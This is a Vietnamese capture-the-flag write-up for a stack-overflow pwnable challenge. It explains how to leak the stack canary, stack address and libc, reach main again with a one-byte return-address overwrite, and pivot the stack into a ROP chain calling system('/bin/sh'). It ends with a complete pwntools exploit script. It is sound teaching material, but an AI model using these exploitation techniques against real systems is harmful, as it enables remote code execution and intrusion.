# a_gift_for_AT23---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài a_gift_for_AT23 cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu

Đây là 1 bài stack có Canary thôi, giờ ta hãy đọc code nó như thế nào

```C
__int64 gift()
{
  int v1; // [rsp+8h] [rbp-28h]
  int v2; // [rsp+Ch] [rbp-24h]
  char buf[24]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 v4; // [rsp+28h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v1 = 0;
  puts("Welcome to my small gift!");
  while ( v1 <= 1 )
  {
    printf("> ");
    v2 = read(0, buf, 0x40uLL);          // BOF
    putchar(10);
    if ( v2 < 0 )
      return 0xFFFFFFFFLL;
    printf("My gift: ");
    puts(buf);
    ++v1;
  }
  return 0LL;
}
```

Chúng ta chỉ có 2 lần, nhiêu đây là không đủ để leak **Canary** + **Stack** + **Libc** và ghi đè vào RIP. Phải có cách nào tăng số lần này lên chứ.

<img width="690" height="215" alt="image" src="https://github.com/user-attachments/assets/930eb5ae-cd89-42b4-bbba-37a813b642e3" />

Tại RIP của bài, nó là 1 thằng `PIE`, trùng hợp hay thì `main()` bắt đầu từ 

<img width="573" height="160" alt="image" src="https://github.com/user-attachments/assets/b3a80712-bdfc-4a58-9ba5-2f9e32d8f499" />

Vậy ta chỉ cần thay đổi 1 byte cuối của RIP thành `a2` là có thêm 2 lần rồi. Vậy các bước của chúng ta sẽ là leak **Canary** + **Stack**, sau đó quay về `main()` rồi leak **Libc** rồi ghi ROPchain vào là xong.

## 2. Cách thực thi

Đầu tiên là leak **Canary** và **Stack**. Stack frame của `gift()` mình có để ở trên, các bạn có thể nhìn lên mà suy ra offset.

```Python
payload = b'A' * 25
p.sendafter(b'> ', payload)

p.recvuntil(b'A' * 25)
canary = u64(b'\x00' + p.recv(7))
log.success(f'Canary : {hex(canary)}')

rbp = u64(p.recv(6) + b'\x00\x00')
log.success(f'RBP : {hex(rbp)}')

fake_rbp = rbp + 0x10
payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp)
payload += b'\xa2'
p.sendafter(b'> ', payload)
```

Sau đó là leak **Libc**

```Python
p.sendafter(b'> ', b'A' * 0x40)

p.recvuntil(b'A' * 0x40)
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a641
log.success(f'Libc Base : {hex(libc.address)}')
```

Giờ là khúc khó nhất, ta không thể ghi hoàn toàn 1 chuỗi ROPchain `system(/bin/sh)` được vì ở `buf` chỉ có 24 mà ghi vào RIP cũng chỉ ghi được có 24, vậy thì làm sao ?

Lúc này ta sẽ sử dụng song song **Stack Pivot** luôn. Ta sẽ setup `pop rdi` + `/bin/sh` + `leave ret` ở RIP, sau đó sửa RBP thành buf và set up `ret` + `system` là xong.

```Python
pop_rdi = libc.address + 0x3d61d
ret = libc.address + 0x289fe 
binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']
leave_ret = libc.address + 0x29bc9

payload = p64(ret)
payload += p64(system)
payload += p64(0xdeadbeef)
payload += p64(canary)
payload += p64(rbp-0x40)
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(leave_ret)
```

<img width="1031" height="236" alt="image" src="https://github.com/user-attachments/assets/73c0393b-92a8-49aa-a738-1f1b4e50653e" />

Khi nhảy vào RIP thì nó thực thi `pop rdi bin/sh`, sau đó `leave ret` sẽ dùng RBP thành RSP trỏ vào thực thi tiếp `ret + system` là xong có flag. 🐧

## 3. Exploit

```Python
from pwn import *

libc = ELF('./libc.so.6')

p = process('./a_gift_for_AT23_patched')
# p = remote('62.171.183.36', 30011)

payload = b'A' * 25
p.sendafter(b'> ', payload)

p.recvuntil(b'A' * 25)
canary = u64(b'\x00' + p.recv(7))
log.success(f'Canary : {hex(canary)}')

rbp = u64(p.recv(6) + b'\x00\x00')
log.success(f'RBP : {hex(rbp)}')

fake_rbp = rbp + 0x10
payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp)
payload += b'\xa2'
p.sendafter(b'> ', payload)

p.sendafter(b'> ', b'A' * 0x40)

p.recvuntil(b'A' * 0x40)
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a641
log.success(f'Libc Base : {hex(libc.address)}')

pop_rdi = libc.address + 0x3d61d
ret = libc.address + 0x289fe 
binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']
leave_ret = libc.address + 0x29bc9

payload = p64(ret)
payload += p64(system)
payload += p64(0xdeadbeef)
payload += p64(canary)
payload += p64(rbp-0x40)
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(leave_ret)


p.sendafter(b'> ', payload)

p.interactive()
```
